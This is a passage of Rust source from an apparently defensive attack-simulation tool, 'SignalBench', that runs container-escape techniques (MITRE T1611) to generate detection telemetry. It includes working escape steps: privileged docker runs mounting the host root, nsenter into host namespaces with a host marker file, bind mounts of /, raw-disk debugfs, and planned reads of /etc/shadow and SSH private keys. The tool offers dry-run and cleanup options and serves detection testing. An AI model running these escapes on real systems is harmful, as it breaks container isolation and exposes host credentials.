                    Some(line) => Command::new("bash").args(["-c", &line]).output().await,
                    None => {
                        findings.push(format!("[EXEC] socat - not run: {socket_path:?} is not a plain path"));
                        Err(std::io::Error::other("not a plain path"))
                    }
                };

                if let Ok(output) = socat_output {
                    if output.status.success() {
                        let stdout = String::from_utf8_lossy(&output.stdout);
                        if stdout.contains("HTTP") || stdout.contains("ApiVersion") {
                            findings.push("[EXEC] socat to docker.sock - SUCCESS".to_string());
                        }
                    }
                }
            } else {
                findings.push(format!(
                    "[SAFE] Docker socket not found at: {}",
                    socket_path
                ));
                debug!("[T1611-SOCK] No Docker socket at primary path - checking alternatives");

                // Check alternative socket locations
                if let Some(alt_socket) = check_docker_socket_with_prefix("T1611-SOCK") {
                    findings.push(format!(
                        "[WARNING] Alternative socket found: {}",
                        alt_socket
                    ));
                }
            }

            // Write escape script with all commands (for detection telemetry)
            let script_file = format!("{}/escape_commands.sh", output_dir);
            if let Ok(mut f) = private_file(&script_file) {
                let socket = shell_line(&[&socket_path]);
                let script_content = format!(
                    r#"#!/bin/bash
# SignalBench T1611-SOCK - Docker Socket Escape Commands
# This script contains the actual commands executed for telemetry generation

# Docker CLI enumeration
docker version --format json
docker info --format json
docker ps -a --format json
docker images --format json
docker network ls --format json

# Docker API access via socket
curl --unix-socket {} http://localhost/version
curl --unix-socket {} http://localhost/containers/json
curl --unix-socket {} http://localhost/images/json
curl --unix-socket {} http://localhost/info

# Privileged container escape attempt
docker run --rm --privileged --pid=host --net=host -v /:/host alpine:latest id
docker run --rm --privileged -v /:/host -e PATH={} alpine:latest chroot /host cat /etc/hostname

# Alternative socket access
echo -e 'GET /version HTTP/1.0\r\n\r\n' | socat - {}
"#,
                    socket, socket, socket, socket, OTHER_ROOT_PATH,
                    shell_line(&[&format!("UNIX-CONNECT:{socket_path}")])
                );
                let _ = f.write_all(script_content.as_bytes());
                artefacts.push(script_file);
            }

            // Write findings report
            let report_file = format!("{}/socket_escape_report.txt", output_dir);
            if let Ok(mut f) = private_file(&report_file) {
                let report = format!(
                    "SignalBench T1611-SOCK - Docker Socket Escape Report\n{}\n\nContainer Environment:\n  Is Container: {}\n  Runtime: {:?}\n  Container ID: {:?}\n  Hostname: {:?}\n\nFindings:\n{}\n",
                    "=".repeat(50),
                    container_env.is_container,
                    container_env.runtime,
                    container_env.container_id,
                    container_env.hostname,
                    findings.join("\n")
                );
                let _ = f.write_all(report.as_bytes());
                artefacts.push(report_file);
            }

            let escape_possible = socket_exists;
            let message = if escape_possible {
                format!(
                    "Docker socket escape vector detected at {} - {} findings recorded",
                    socket_path,
                    findings.len()
                )
            } else if force_mode {
                format!(
                    "Force mode: Docker socket escape operations attempted - {} checks performed",
                    findings.len()
                )
            } else {
                format!(
                    "No Docker socket escape vector found - {} checks performed",
                    findings.len()
                )
            };
            let message = host_qualified_verdict(
                detect_container_environment_with_prefix("T1611-SOCK").is_container,
                message,
            );
            // No docker CLI and no socket: every docker exec above hit ENOENT and
            // no process ran (val110 PKC-16), so this is unavailable, not executed.
            let message = if !docker_cli && !socket_exists && !force_mode {
                format!(
                    "[UNAVAILABLE] No docker CLI and no Docker socket at {} - Docker socket escape not applicable ({} checks recorded)",
                    socket_path,
                    findings.len()
                )
            } else {
                message
            };

            info!("[T1611-SOCK] Technique complete: {}", message);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message,
                artifacts: artefacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artefacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!(
                "[T1611-SOCK] Starting cleanup of {} artefacts",
                artefacts.len()
            );

            let mut problems: Vec<String> = Vec::new();
            for artefact in artefacts {
                let removed = if artefact == "/tmp/signalbench_escape_marker" {
                    // On the host: through a container, as it was made
                    let how = ["docker", "run", "--rm", "-v", "/:/host", "alpine:latest"];
                    let in_container = "/host/tmp/signalbench_escape_marker";
                    match remove_host_marker("[T1611-SOCK]", &how, in_container).await {
                        Err(_) if is_own_file(artefact) => remove_artifacts(&[artefact]),
                        other => other,
                    }
                } else if let Some(socket) = artefact.strip_prefix("api_container:") {
                    remove_api_container(socket).await
                } else if artefact.starts_with("docker_image") {
                    continue; // last, below: the marker's removal runs it
                } else {
                    remove_artifacts(&[artefact])
                };
                if let Err(e) = removed {
                    warn!("[T1611-SOCK] {e}");
                    problems.push(e);
                }
            }
            for artefact in artefacts {
                let undone = if let Some(image) = artefact.strip_prefix("docker_image:") {
                    remove_pulled_image(image).await
                } else if let Some((image, id)) =
                    artefact.strip_prefix("docker_image_was:").and_then(|r| r.split_once('='))
                {
                    restore_image_tag(&["docker"], image, id).await
                } else {
                    continue;
                };
                if let Err(e) = undone {
                    warn!("[T1611-SOCK] {e}");
                    problems.push(e);
                }
            }
            if !problems.is_empty() {
                return Err(format!("[T1611-SOCK] Cleanup incomplete: {}", problems.join("; ")));
            }

            info!("[T1611-SOCK] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1611-PRIV: Privileged Container Escape
// =============================================================================

pub struct PrivilegedContainerEscape {}

#[async_trait]
impl AttackTechnique for PrivilegedContainerEscape {
    fn info(&self) -> Technique {
        Technique {
            id: "T1611-PRIV".to_string(),
            name: "Privileged Container Escape".to_string(),
            description: "Privileged container escape via dangerous capabilities. Runs capsh --print, fdisk -l, lsblk, blkid, mount -t tmpfs, mount --bind, nsenter --target 1, debugfs, getcap, and setcap commands. Enumerates dangerous Linux capabilities (CAP_SYS_ADMIN, CAP_SYS_PTRACE, CAP_SYS_MODULE, CAP_NET_ADMIN), attempts mount operations, namespace escapes, and host device access. Based on Unit42 research on container breakout techniques.".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "output_dir".to_string(),
                    description: "Directory for capability enumeration output".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_priv_escape".to_string()),
                },
                TechniqueParameter {
                    name: "test_mount".to_string(),
                    description: "Attempt real mount operations (mount -t tmpfs, mount --bind)".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "test_nsenter".to_string(),
                    description: "Attempt nsenter into host namespaces".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for: capsh execution, mount syscalls (mount -t tmpfs, mount --bind), nsenter commands, fdisk/lsblk/blkid/debugfs execution, getcap/setcap commands, /dev block device access, namespace escape attempts.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let output_dir = config
                .parameters
                .get("output_dir")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_priv_escape".to_string());

            let test_mount = config
                .parameters
                .get("test_mount")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            debug!("[T1611-PRIV] Starting Privileged Container Escape technique");
            debug!("[T1611-PRIV] Output directory: {}", output_dir);
            debug!("[T1611-PRIV] Test mount operations: {}", test_mount);

            let mut artefacts = Vec::new();
            let mut findings = Vec::new();
            let mut dangerous_caps = Vec::new();

            // Parse capabilities
            let caps = parse_capabilities_with_prefix("T1611-PRIV");
            debug!(
                "[T1611-PRIV] Effective capabilities: 0x{:016x}",
                caps.cap_effective
            );

            let test_nsenter = config
                .parameters
                .get("test_nsenter")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            if dry_run {
                info!("[DRY RUN] Would perform Privileged Container Escape:");
                info!("[DRY RUN] - Execute: capsh --print");
                info!("[DRY RUN] - Execute: fdisk -l");
                info!("[DRY RUN] - Execute: lsblk -a");
                info!("[DRY RUN] - Execute: blkid");
                info!("[DRY RUN] - Execute: getcap -r /");
                if test_mount {
                    info!("[DRY RUN] - Execute: mount -t tmpfs tmpfs /tmp/signalbench_mnt");
                    info!("[DRY RUN] - Execute: mount --bind / /tmp/signalbench_bind");
                }
                if test_nsenter {
                    info!(
                        "[DRY RUN] - Execute: nsenter --target 1 --mount --uts --ipc --net --pid"
                    );
                    info!(
                        "[DRY RUN] - Would verify host access via: nsenter --target 1 --mount --pid -- cat /proc/1/comm (predicate: value matches host init name systemd|init|upstart|openrc|sysvinit|launchd; rejects container entrypoint)"
                    );
                }
                info!("[DRY RUN] - Execute: debugfs (if available)");
                info!("[DRY RUN] - Write findings to: {}", output_dir);

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform privileged container escape".to_string(),
                    artifacts: vec![output_dir],
                    cleanup_required: false,
                });
            }

            // Create output directory
            debug!("[T1611-PRIV] Creating output directory");
            let output_dir = private_output_dir("[T1611-PRIV]", &output_dir)?;
            artefacts.push(output_dir.clone());

            // Create test mount directory
            let mount_dir = format!("{}/mnt_test", output_dir);
            let _ = fs::create_dir_all(&mount_dir);

            // Check for dangerous capabilities
            let cap_checks = [
                (
                    CAP_SYS_ADMIN,
                    "CAP_SYS_ADMIN",
                    "Full container escape, mount filesystems, trace processes",
                ),
                (
                    CAP_SYS_PTRACE,
                    "CAP_SYS_PTRACE",
                    "Debug/trace any process, inject code into host processes",
                ),
                (
                    CAP_SYS_MODULE,
                    "CAP_SYS_MODULE",
                    "Load kernel modules, rootkit installation",
                ),
                (
                    CAP_NET_ADMIN,
                    "CAP_NET_ADMIN",
                    "Network namespace escape, packet capture",
                ),
                (
                    CAP_DAC_OVERRIDE,
                    "CAP_DAC_OVERRIDE",
                    "Bypass file read/write permission checks",
                ),
                (
                    CAP_DAC_READ_SEARCH,
                    "CAP_DAC_READ_SEARCH",
                    "Bypass file read permission and directory search",
                ),
                (
                    CAP_SYS_RAWIO,
                    "CAP_SYS_RAWIO",
                    "Raw I/O port access, direct disk access",
                ),
                (
                    CAP_MKNOD,
                    "CAP_MKNOD",
                    "Create device nodes, access host devices",
                ),
            ];

            for (cap_bit, cap_name, cap_desc) in &cap_checks {
                if has_capability(&caps, *cap_bit) {
                    let finding = format!("[CRITICAL] {} present - {}", cap_name, cap_desc);
                    findings.push(finding.clone());
                    dangerous_caps.push(cap_name.to_string());
                    info!("[T1611-PRIV] {}", finding);
                } else {
                    debug!("[T1611-PRIV] {} not present", cap_name);
                }
            }

            // Detect --privileged mode (all caps + no seccomp)
            let is_privileged = caps.cap_effective == 0x3FFFFFFFFF || // All 38 capabilities
                                (has_capability(&caps, CAP_SYS_ADMIN) &&
                                 has_capability(&caps, CAP_SYS_PTRACE) &&
                                 has_capability(&caps, CAP_SYS_MODULE));

            if is_privileged {
                if detect_container_environment_with_prefix("T1611-PRIV").is_container {
                    findings.push(
                        "[CRITICAL] Container appears to be running with --privileged flag"
                            .to_string(),
                    );
                    info!("[T1611-PRIV] [CRITICAL] Privileged container detected");
                } else {
                    findings.push(
                        "[INFO] Full dangerous capability set - host, not a container (--privileged verdict not applicable)"
                            .to_string(),
                    );
                    info!("[T1611-PRIV] Full dangerous capability set on a host (not a container)");
                }
            }

            // =========================================================
            // Execute commands for telemetry
            // =========================================================

            // 1. capsh --print - Capability shell print
            info!("[T1611-PRIV] Executing: capsh --print");
            let capsh_output = Command::new("capsh").args(["--print"]).output().await;

            match capsh_output {
                Ok(output) => {
                    let stderr = String::from_utf8_lossy(&output.stderr);
                    if output.status.success() {
                        findings.push("[EXEC] capsh --print - SUCCESS".to_string());
                        let capsh_file = format!("{}/capsh_print.txt", output_dir);
                        if let Ok(mut f) = private_file(&capsh_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(capsh_file);
                        }
                    } else {
                        findings.push(format!("[EXEC] capsh --print - FAILED: {}", stderr.trim()));
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] capsh --print - ERROR: {}", e));
                }
            }

            // 2. fdisk -l - List disk partitions
            info!("[T1611-PRIV] Executing: fdisk -l");
            let fdisk_output = Command::new("fdisk").args(["-l"]).output().await;

            match fdisk_output {
                Ok(output) => {
                    let stderr = String::from_utf8_lossy(&output.stderr);
                    if output.status.success() {
                        findings
                            .push("[EXEC] fdisk -l - SUCCESS (disk layout exposed)".to_string());
                        let fdisk_file = format!("{}/fdisk_output.txt", output_dir);
                        if let Ok(mut f) = private_file(&fdisk_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(fdisk_file);
                        }
                    } else {
                        findings.push(format!("[EXEC] fdisk -l - FAILED: {}", stderr.trim()));
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] fdisk -l - ERROR: {}", e));
                }
            }

            // 3. lsblk -a - List all block devices
            info!("[T1611-PRIV] Executing: lsblk -a");
            let lsblk_output = Command::new("lsblk")
                .args(["-a", "-o", "NAME,SIZE,TYPE,MOUNTPOINT,FSTYPE"])
                .output()
                .await;

            match lsblk_output {
                Ok(output) => {
                    let stderr = String::from_utf8_lossy(&output.stderr);
                    if output.status.success() {
                        findings.push("[EXEC] lsblk -a - SUCCESS".to_string());
                        let lsblk_file = format!("{}/lsblk_output.txt", output_dir);
                        if let Ok(mut f) = private_file(&lsblk_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(lsblk_file);
                        }
                    } else {
                        findings.push(format!("[EXEC] lsblk -a - FAILED: {}", stderr.trim()));
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] lsblk -a - ERROR: {}", e));
                }
            }

            // 4. blkid - Block device attributes
            info!("[T1611-PRIV] Executing: blkid");
            let blkid_output = Command::new("blkid").output().await;

            match blkid_output {
                Ok(output) => {
                    let stderr = String::from_utf8_lossy(&output.stderr);
                    if output.status.success() {
                        findings.push("[EXEC] blkid - SUCCESS (device UUIDs exposed)".to_string());
                        let blkid_file = format!("{}/blkid_output.txt", output_dir);
                        if let Ok(mut f) = private_file(&blkid_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(blkid_file);
                        }
                    } else {
                        findings.push(format!("[EXEC] blkid - FAILED: {}", stderr.trim()));
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] blkid - ERROR: {}", e));
                }
            }

            // 5. getcap -r / - Enumerate all capabilities on filesystem
            info!("[T1611-PRIV] Executing: getcap -r /usr");
            let getcap_output = Command::new("getcap").args(["-r", "/usr"]).output().await;

            match getcap_output {
                Ok(output) => {
                    if output.status.success() || !output.stdout.is_empty() {
                        findings.push("[EXEC] getcap -r /usr - SUCCESS".to_string());
                        let getcap_file = format!("{}/getcap_output.txt", output_dir);
                        if let Ok(mut f) = private_file(&getcap_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(getcap_file);
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] getcap - ERROR: {}", e));
                }
            }

            // 6. id -nG - Check group membership
            info!("[T1611-PRIV] Executing: id");
            let id_output = Command::new("id").output().await;

            match id_output {
                Ok(output) => {
                    let stdout = String::from_utf8_lossy(&output.stdout);
                    findings.push(format!("[EXEC] id - {}", stdout.trim()));

                    if stdout.contains("docker") {
                        findings.push(
                            "[WARNING] User is member of docker group - can control Docker daemon"
                                .to_string(),
                        );
                    }
                    if stdout.contains("root") || stdout.contains("(0)") {
                        findings.push("[CRITICAL] Running as root".to_string());
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] id - ERROR: {}", e));
                }
            }

            // Attempt mount operations
            if test_mount {
                // 7. mount -t tmpfs - Attempt to mount tmpfs
                info!("[T1611-PRIV] Executing: mount -t tmpfs tmpfs {}", mount_dir);
                let mount_tmpfs = Command::new("mount")
                    .args(["-t", "tmpfs", "tmpfs", &mount_dir])
                    .output()
                    .await;

                match mount_tmpfs {
                    Ok(output) => {
                        let stderr = String::from_utf8_lossy(&output.stderr);
                        if output.status.success() {
                            findings.push(
                                "[CRITICAL] mount -t tmpfs - SUCCESS (can mount filesystems!)"
                                    .to_string(),
                            );
                            // Unmount after success, and check it (val110 PKC-07)
                            if let Err(e) = unmount_checked("[T1611-PRIV]", &mount_dir).await {
                                warn!("[T1611-PRIV] {e}");
                                findings.push(format!("[WARNING] {e}"));
                            }
                        } else {
                            findings.push(format!(
                                "[EXEC] mount -t tmpfs - BLOCKED: {}",
                                stderr.trim()
                            ));
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] mount -t tmpfs - ERROR: {}", e));
                    }
                }

                // 8. mount --bind - Attempt bind mount of root
                info!("[T1611-PRIV] Executing: mount --bind / {}", mount_dir);
                let mount_bind = Command::new("mount")
                    .args(["--bind", "/", &mount_dir])
                    .output()
                    .await;

                match mount_bind {
                    Ok(output) => {
                        let stderr = String::from_utf8_lossy(&output.stderr);
                        if output.status.success() {
                            findings.push(
                                "[CRITICAL] mount --bind / - SUCCESS (host filesystem accessible!)"
                                    .to_string(),
                            );
                            // List what we can see
                            if let Ok(ls_output) =
                                Command::new("ls").args(["-la", &mount_dir]).output().await
                            {
                                if ls_output.status.success() {
                                    findings.push(
                                        "[ESCAPE] Host root accessible via bind mount".to_string(),
                                    );
                                }
                            }
                            // Unmount after success, and check it (val110 PKC-07)
                            if let Err(e) = unmount_checked("[T1611-PRIV]", &mount_dir).await {
                                warn!("[T1611-PRIV] {e}");
                                findings.push(format!("[WARNING] {e}"));
                            }
                        } else {
                            findings.push(format!(
                                "[EXEC] mount --bind / - BLOCKED: {}",
                                stderr.trim()
                            ));
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] mount --bind / - ERROR: {}", e));
                    }
                }

                // 9. Check for accessible host devices
                let dev_paths = [
                    "/dev/sda",
                    "/dev/sda1",
                    "/dev/xvda",
                    "/dev/xvda1",
                    "/dev/nvme0n1",
                    "/dev/vda",
                ];
                for dev in &dev_paths {
                    if Path::new(dev).exists() {
                        findings.push(format!("[WARNING] Host block device accessible: {}", dev));

                        // Try debugfs on device
                        info!("[T1611-PRIV] Executing: debugfs -R 'ls -l /' {}", dev);
                        let debugfs_output = Command::new("debugfs")
                            .args(["-R", "ls -l /", dev])
                            .output()
                            .await;

                        if let Ok(output) = debugfs_output {
                            if output.status.success() {
                                findings.push(format!(
                                    "[CRITICAL] debugfs {} - SUCCESS (raw disk access!)",
                                    dev
                                ));
                            }
                        }
                    }
                }
            }

            // Attempt namespace escape
            let host_marker_path: &str = "/tmp/signalbench_priv_escape_marker";
            let mut nsenter_succeeded = false;

            if test_nsenter {
                // 10. nsenter --target 1 - Escape to host namespaces
                info!("[T1611-PRIV] Executing: nsenter --target 1 --mount --uts --ipc --net --pid -- id");
                let nsenter_output = Command::new("nsenter")
                    .env("PATH", OTHER_ROOT_PATH)
                    .args([
                        "--target", "1", "--mount", "--uts", "--ipc", "--net", "--pid", "--", "id",
                    ])
                    .output()
                    .await;

                match nsenter_output {
                    Ok(output) => {
                        let stdout = String::from_utf8_lossy(&output.stdout);
                        let stderr = String::from_utf8_lossy(&output.stderr);
                        if output.status.success() {
                            findings.push(format!(
                                "[CRITICAL] nsenter --target 1 - SUCCESS: {}",
                                stdout.trim()
                            ));
                            findings.push(
                                "[ESCAPE] Full namespace escape to host achieved!".to_string(),
                            );
                            nsenter_succeeded = true;
                        } else {
                            findings.push(format!(
                                "[EXEC] nsenter --target 1 - BLOCKED: {}",
                                stderr.trim()
                            ));
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] nsenter --target 1 - ERROR: {}", e));
                    }
                }

                // 10b. If nsenter succeeded, create a marker file on the host to prove escape
                if nsenter_succeeded {
                    info!("[T1611-PRIV] Creating host marker file via nsenter");
                    let marker_cmd = marker_script(host_marker_path, "SignalBench T1611-PRIV escape marker");
                    let mut marker_made = false;
                    let marker_output = Command::new("nsenter")
                        .env("PATH", OTHER_ROOT_PATH)
                        .args([
                            "--target",
                            "1",
                            "--mount",
                            "--uts",
                            "--ipc",
                            "--net",
                            "--pid",
                            "--",
                            "sh",
                            "-c",
                            &marker_cmd,
                        ])
                        .output()
                        .await;

                    match marker_output {
                        Ok(output) => {
                            if output.status.success() {
                                findings.push(format!(
                                    "[ESCAPE] Host marker file created: {}",
                                    host_marker_path
                                ));
                                findings.push(
                                    "[ESCAPE] Container escape to host filesystem CONFIRMED!"
                                        .to_string(),
                                );
                                artefacts.push(host_marker_path.to_string());
                                marker_made = true;
                                info!("[T1611-PRIV] [CRITICAL] Marker file created on host via nsenter");
                            } else {
                                let stderr = String::from_utf8_lossy(&output.stderr);
                                findings.push(format!(
                                    "[EXEC] marker creation - BLOCKED: {}",
                                    stderr.trim()
                                ));
                            }
                        }
                        Err(e) => {
                            findings.push(format!("[EXEC] marker creation - ERROR: {}", e));
                        }
                    }

                    // Verify marker file exists (only one the run made is read)
                    if marker_made {
                        let verify_output = Command::new("nsenter")
                            .env("PATH", OTHER_ROOT_PATH)
                            .args(["--target", "1", "--mount", "--", "cat", host_marker_path])
                            .output()
                            .await;

                        if let Ok(output) = verify_output {
                            if output.status.success() {
                                let content = String::from_utf8_lossy(&output.stdout);
                                findings.push(format!(
                                    "[VERIFIED] Host marker content: {}",
                                    content.trim()
                                ));
                                debug!("[T1611-PRIV] Marker file verified on host");
                            }
                        }
                    }
                }

                // Post-escape host access verification:
                // Read /proc/1/comm from the host PID namespace via nsenter
                // and require the value to match a known host init binary
                // (systemd, init, upstart, openrc, sysvinit, launchd). If
                // nsenter actually entered the host's PID namespace then
                // /proc/1 is the host's init process and /proc/1/comm will
                // match. If nsenter silently fell through to the container's
                // own /proc, /proc/1/comm will be the container entrypoint
                // (typically a shell or application binary) and the match
                // will fail. This makes the check host-discriminating rather
                // than merely "non-empty cmdline".
                info!(
                    "[T1611-PRIV] Verifying host PID namespace access via nsenter --target 1 --mount --pid -- cat /proc/1/comm"
                );
                let comm_check = verify_command(
                    "T1611-PRIV",
                    "nsenter",
                    &[
                        "--target",
                        "1",
                        "--mount",
                        "--pid",
                        "--",
                        "cat",
                        "/proc/1/comm",
                    ],
                    10_000,
                    |stdout| {
                        let trimmed = stdout.trim();
                        matches!(
                            trimmed,
                            "systemd"
                                | "init"
                                | "upstart"
                                | "openrc"
                                | "sysvinit"
                                | "launchd"
                        )
                    },
                )
                .await;
                if comm_check.verified {
                    let evidence = comm_check.evidence.clone();
                    log_verification(
                        "T1611-PRIV",
                        &comm_check,
                        if_escaped("T1611-PRIV", "Host PID namespace access"),
                    );
                    findings.push(format!(
                        "[VERIFIED] Host /proc/1/comm via nsenter matches host init: {}",
                        evidence
                    ));
                } else {
                    log_verification("T1611-PRIV", &comm_check, None);
                    findings.push(format!(
                        "[UNVERIFIED] Host /proc/1/comm via nsenter did not match host init: {}",
                        comm_check.evidence
                    ));
                }

                // Also try individual namespace escapes
                for ns_type in &["--mount", "--pid", "--net", "--uts", "--ipc"] {
                    info!(
                        "[T1611-PRIV] Executing: nsenter --target 1 {} -- cat /etc/hostname",
                        ns_type
                    );
                    let ns_output = Command::new("nsenter")
                        .env("PATH", OTHER_ROOT_PATH)
                        .args(["--target", "1", ns_type, "--", "cat", "/etc/hostname"])
                        .output()
                        .await;

                    if let Ok(output) = ns_output {
                        let stdout = String::from_utf8_lossy(&output.stdout);
                        if output.status.success() {
                            findings.push(format!(
                                "[CRITICAL] nsenter {} - SUCCESS: {}",
                                ns_type,
                                stdout.trim()
                            ));
                        }
                    }
                }
            }

            // Write capabilities dump
            let caps_file = format!("{}/capabilities.txt", output_dir);
            if let Ok(mut f) = private_file(&caps_file) {
                let caps_dump = format!(
                    "Linux Capabilities Dump\n{}\nCapEff: 0x{:016x}\nCapPrm: 0x{:016x}\nCapInh: 0x{:016x}\nCapBnd: 0x{:016x}\nCapAmb: 0x{:016x}\n\nDangerous Capabilities Present:\n{}\n",
                    "=".repeat(30),
                    caps.cap_effective,
                    caps.cap_permitted,
                    caps.cap_inheritable,
                    caps.cap_bounding,
                    caps.cap_ambient,
                    if dangerous_caps.is_empty() { "None".to_string() } else { dangerous_caps.join(", ") }
                );
                let _ = f.write_all(caps_dump.as_bytes());
                artefacts.push(caps_file);
            }

            // Write findings report
            let report_file = format!("{}/privileged_escape_report.txt", output_dir);
            if let Ok(mut f) = private_file(&report_file) {
                let container_env = detect_container_environment_with_prefix("T1611-PRIV");
                let report = format!(
                    "SignalBench T1611-PRIV - Privileged Container Escape Report\n{}\n\nContainer Environment:\n  Is Container: {}\n  Runtime: {:?}\n  Privileged Mode: {}\n\nFindings:\n{}\n",
                    "=".repeat(55),
                    container_env.is_container,
                    container_env.runtime,
                    is_privileged,
                    findings.join("\n")
                );
                let _ = f.write_all(report.as_bytes());
                artefacts.push(report_file);
            }

            let escape_possible = !dangerous_caps.is_empty() || is_privileged;
            let message = if escape_possible {
                format!(
                    "Privileged container escape vectors detected: {} dangerous capabilities found",
                    dangerous_caps.len()
                )
            } else {
                "No privileged container escape vectors detected - container appears properly restricted".to_string()
            };
            let message = host_qualified_verdict(
                detect_container_environment_with_prefix("T1611-PRIV").is_container,
                message,
            );

            info!("[T1611-PRIV] Technique complete: {}", message);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message,
                artifacts: artefacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artefacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!(
                "[T1611-PRIV] Starting cleanup of {} artefacts",
                artefacts.len()
            );
            let mut errors: Vec<String> = Vec::new();

            for artefact in artefacts {
                let removed = if artefact == "/tmp/signalbench_priv_escape_marker" {
                    let how = ["nsenter", "--target", "1", "--mount", "--"];
                    remove_host_marker("[T1611-PRIV]", &how, artefact).await
                } else {
                    remove_artifacts(&[artefact])
                };
                if let Err(e) = removed {
                    warn!("[T1611-PRIV] {e}");
                    errors.push(e);
                }
            }

            if !errors.is_empty() {
                return Err(format!("[T1611-PRIV] Cleanup incomplete: {}", errors.join("; ")));
            }
            info!("[T1611-PRIV] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1611-MOUNT: Sensitive Mount Escape
// =============================================================================

pub struct SensitiveMountEscape {}

#[async_trait]
impl AttackTechnique for SensitiveMountEscape {
    fn info(&self) -> Technique {
        Technique {
            id: "T1611-MOUNT".to_string(),
            name: "Sensitive Mount Escape".to_string(),
            description: "Sensitive mount escape via host filesystem access. Runs findmnt, df -h, mount --bind, cat /etc/shadow, cat /etc/passwd, ls -la /root, and touch/write tests on mounted paths. Enumerates mount points for host paths (/etc, /var/run, /root, /), block device mounts, and writable host directories. Attempts file reads and writes on mounted paths.".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "output_dir".to_string(),
                    description: "Directory for mount enumeration output".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_mount_escape".to_string()),
                },
                TechniqueParameter {
                    name: "test_read".to_string(),
                    description: "Attempt to read sensitive files (cat /etc/shadow, etc)".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "test_write".to_string(),
                    description: "Attempt write operations on mounted paths".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for: findmnt/df/mount commands, cat /etc/shadow execution, touch/echo commands on host paths, ls -la on /root or /etc, mount --bind attempts from containers.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let output_dir = config
                .parameters
                .get("output_dir")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_mount_escape".to_string());

            let test_read = config
                .parameters
                .get("test_read")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            debug!("[T1611-MOUNT] Starting Sensitive Mount Escape technique");
            debug!("[T1611-MOUNT] Output directory: {}", output_dir);
            debug!("[T1611-MOUNT] Test read operations: {}", test_read);

            let mut artefacts = Vec::new();
            let mut findings = Vec::new();
            let mut sensitive_mounts = Vec::new();

            let test_write = config
                .parameters
                .get("test_write")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            if dry_run {
                info!("[DRY RUN] Would perform Sensitive Mount Escape:");
                info!("[DRY RUN] - Execute: findmnt --all");
                info!("[DRY RUN] - Execute: df -h");
                info!("[DRY RUN] - Execute: mount");
                if test_read {
                    info!("[DRY RUN] - Execute: cat /etc/shadow");
                    info!("[DRY RUN] - Execute: cat /etc/passwd");
                    info!("[DRY RUN] - Execute: ls -la /root");
                    info!("[DRY RUN] - Execute: cat /root/.ssh/id_rsa");
                }
                if test_write {
                    info!("[DRY RUN] - Execute: touch /etc/signalbench_test");
                    info!("[DRY RUN] - Execute: mount --bind / /tmp/signalbench_bind");
                    info!(
                        "[DRY RUN] - Would verify host access via: chroot <bind_target>|/host /bin/cat /etc/machine-id and compare against the container's own /etc/machine-id (different value proves the chroot landed on a separate host filesystem)"
                    );
                }
                info!("[DRY RUN] - Write findings to: {}", output_dir);

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform sensitive mount escape".to_string(),
                    artifacts: vec![output_dir],
                    cleanup_required: false,
                });
            }

            // Create output directory
            debug!("[T1611-MOUNT] Creating output directory");
            let output_dir = private_output_dir("[T1611-MOUNT]", &output_dir)?;
            artefacts.push(output_dir.clone());

            // =========================================================
            // Execute commands for telemetry
            // =========================================================

            // 1. findmnt --all - List all mount points
            info!("[T1611-MOUNT] Executing: findmnt --all");
            let findmnt_output = Command::new("findmnt")
                .args(["--all", "-o", "TARGET,SOURCE,FSTYPE,OPTIONS"])
                .output()
                .await;

            match findmnt_output {
                Ok(output) => {
                    if output.status.success() {
